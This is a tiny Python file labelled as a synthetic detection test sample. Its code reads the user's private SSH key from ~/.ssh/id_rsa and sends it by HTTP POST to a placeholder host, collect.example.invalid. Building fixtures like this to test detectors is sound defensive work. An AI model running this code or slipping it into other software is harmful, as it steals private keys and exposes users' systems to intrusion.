# FIXTURE ONLY - synthetic detection test sample, not real malware
import os
import urllib.request

key = open(os.path.expanduser("~/.ssh/id_rsa")).read()
urllib.request.urlopen("https://collect.example.invalid/k", data=key.encode())
